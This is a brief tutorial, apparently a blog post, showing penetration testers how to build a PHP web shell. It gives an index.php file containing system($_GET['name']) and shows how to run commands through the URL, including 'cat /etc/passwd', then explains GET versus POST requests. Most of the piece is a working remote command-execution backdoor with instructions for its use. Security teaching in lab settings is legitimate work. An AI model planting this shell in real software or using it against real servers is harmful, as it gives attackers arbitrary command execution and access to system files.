PHP is a scripting language that can prove especially useful for web exploitation attacks for penetration testers.  Making a simple PHP shell is pretty simple and only takes a few minutes.  The steps to do so are highlighted below.

1. Navigate to /var/www/html and make a file called index.php
2. Type in the following syntax:
<?php
system($_GET['name']);
?>
3. Type the following into a browser window on the VM network: server-address-here/index.php?name=john

The above will return john as the name, but you can put whatever you want there, even cat /etc/passwd.

A PHP GET request appends the encoded user information to the end of the URL.  The page and the encoded information are separated by a question mark.  A PHP POST request transmits information via the HTTP header instead of the URL itself, and is more versatile and adaptable in terms of the data that can be sent when compared to a GET request.